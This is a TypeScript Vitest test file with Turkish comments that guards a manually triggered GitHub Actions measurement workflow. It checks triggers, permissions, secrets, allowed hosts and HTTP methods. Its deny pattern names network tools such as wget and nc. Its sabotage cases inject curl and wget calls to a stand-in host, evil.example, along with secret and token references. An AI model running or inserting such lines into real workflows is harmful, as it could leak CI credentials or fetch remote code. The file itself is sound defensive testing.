// @vitest-environment node
import fs from 'node:fs'
import path from 'node:path'

import { describe, expect, it } from 'vitest'

/**
 * INV-IKINCI-AG-1 (ALT-333): tek seferlik ikinci ağ ölçüm iş akışı yalnız elle tetiklenir, yalnız `contents: read` taşır,
 * sır ve üçüncü taraf eylem kullanmaz ve yalnız yeni.venthub.com.tr arama önerisi ucuna GET atar. Ölçümden sonra dosya silinir
 * (dosya yoksa kapı geçer: silinmiş ömür sonu).
 */
const YOL = path.join(process.cwd(), '.github', 'workflows', 'ikinci-ag-olcumu.yml')
const VAR = fs.existsSync(YOL)
const metin = VAR ? fs.readFileSync(YOL, 'utf8').replace(/\r\n/g, '\n') : ''
const kodSatirlari = (m: string) => m.split('\n').filter((s) => !s.trim().startsWith('#'))

/** Kapı: ihlal listesi (boş = temiz). Sabotaj testi aynı işlevi bozuk metne uygular. */
function ihlaller(m: string): string[] {
  const k = kodSatirlari(m).join('\n')
  const sonuc: string[] = []
  const tetik = /\non:\n((?: {2}.*\n)+)/.exec(k)?.[1] ?? ''
  if (!/^ {2}workflow_dispatch:\s*$/m.test(tetik)) sonuc.push('workflow_dispatch yok')
  if (/^ {2}(?!workflow_dispatch)\S/m.test(tetik)) sonuc.push('workflow_dispatch dışı tetik')
  if (/\bschedule\b|\bcron\b|\bpull_request|\bpush\b/.test(k)) sonuc.push('zamanlama/push/PR tetiği')
  if (!/\npermissions:\n {2}contents: read\n/.test(k)) sonuc.push('permissions contents: read yok')
  if (/(write|write-all|read-all)/.test(k.replace(/permissions:\n {2}contents: read\n/, ''))) sonuc.push('yazma izni ya da kısayol')
  if (/\buses\s*['"]?\s*:/.test(k)) sonuc.push('üçüncü taraf eylem')
  // Hiçbir `${{ }}` ifadesi yok: sır, token, girdi ve olay verisi (github.token, inputs.*, github.event.*) topluca kapalı.
  if (/\$\{\{|\bsecrets\.|\bvars\./.test(k)) sonuc.push('ifade, sır ya da değişken')
  // Şemasız adres ya da başka ağ aracı: yalnız `curl` ve yalnız tek satırda beklenen iki adres.
  if (/\b(wget|nc|ncat|ssh|scp|python|node|perl)\b/.test(k)) sonuc.push('curl dışı ağ aracı')
  for (const s of k.match(/\bcurl\b[^;\n)]*/g) ?? []) {
    if (!/https:\/\/(yeni\.venthub\.com\.tr\/api\/arama\/oneri\?q=fan|api\.ipify\.org)/.test(s)) sonuc.push(`curl satırında beklenmeyen hedef: ${s.trim()}`)
  }
  const adresler = k.match(/https?:\/\/[^\s'")]+/g) ?? []
  for (const a of adresler) {
    if (!a.startsWith('https://yeni.venthub.com.tr/api/arama/oneri?') && a !== 'https://api.ipify.org') sonuc.push(`beklenmeyen adres: ${a}`)
  }
  if (/-X\s*(POST|PUT|DELETE|PATCH)|--request|--data|--json|--form|--upload-file|\s-[dFTX]\s/.test(k)) sonuc.push('GET dışı istek')
  if (/lang=/.test(k)) sonuc.push('lang gönderilmemeli (veritabanına gitmemesi için)')
  return sonuc
}

describe('INV-IKINCI-AG-1', () => {
  it.skipIf(!VAR)('iş akışı temiz', () => {
    expect(ihlaller(metin)).toEqual([])
  })

  it.skipIf(!VAR)('sabotaj: her kilit gevşetilince kapı kırmızı olur', () => {
    const bozuklar: Array<[string, string]> = [
      ['zamanlama', metin.replace('  workflow_dispatch:\n', '  workflow_dispatch:\n  schedule:\n    - cron: "0 * * * *"\n')],
      ['PR tetiği', metin.replace('  workflow_dispatch:\n', '  workflow_dispatch:\n  pull_request:\n')],
      ['yazma izni', metin.replace('\n  contents: read\n', '\n  contents: write\n')],
      ['eylem', metin.replace('      - name: Koşucunun', '      - uses: actions/checkout@v4\n      - name: Koşucunun')],
      ['sır', metin.replace("echo \"kosucu-adresi", "echo \"${{ secrets.X }} kosucu-adresi")],
      ['başka adres', metin.replace('https://api.ipify.org', 'https://example.com/x')],
      ['POST', metin.replace("curl -s -m 8 -o", "curl -s -X POST -m 8 -o")],
      ['lang', metin.replace('oneri?q=fan', 'oneri?q=fan&lang=tr')],
      ['eylem boşluklu', metin.replace('      - name: Koşucunun', '      - uses : actions/checkout@v4\n      - name: Koşucunun')],
      ['eylem tırnaklı', metin.replace('      - name: Koşucunun', '      - "uses": actions/checkout@v4\n      - name: Koşucunun')],
      ['şemasız curl', metin.replace("echo \"kosucu-adresi", "curl -s evil.example/x; echo \"kosucu-adresi")],
      ['--request', metin.replace('curl -s -m 8 -o', 'curl -s --request POST -m 8 -o')],
      ['github.token', metin.replace('run: |', 'env:\n          T: ${{ github.token }}\n        run: |')],
      ['wget', metin.replace("echo \"kosucu-adresi", "wget evil.example; echo \"kosucu-adresi")],
    ]
    for (const [ad, bozuk] of bozuklar) {
      expect(bozuk, `${ad}: sabotaj metni değişmeli`).not.toBe(metin)
      expect(ihlaller(bozuk), `${ad}: kapı kırmızı vermeli`).not.toEqual([])
    }
  })
})
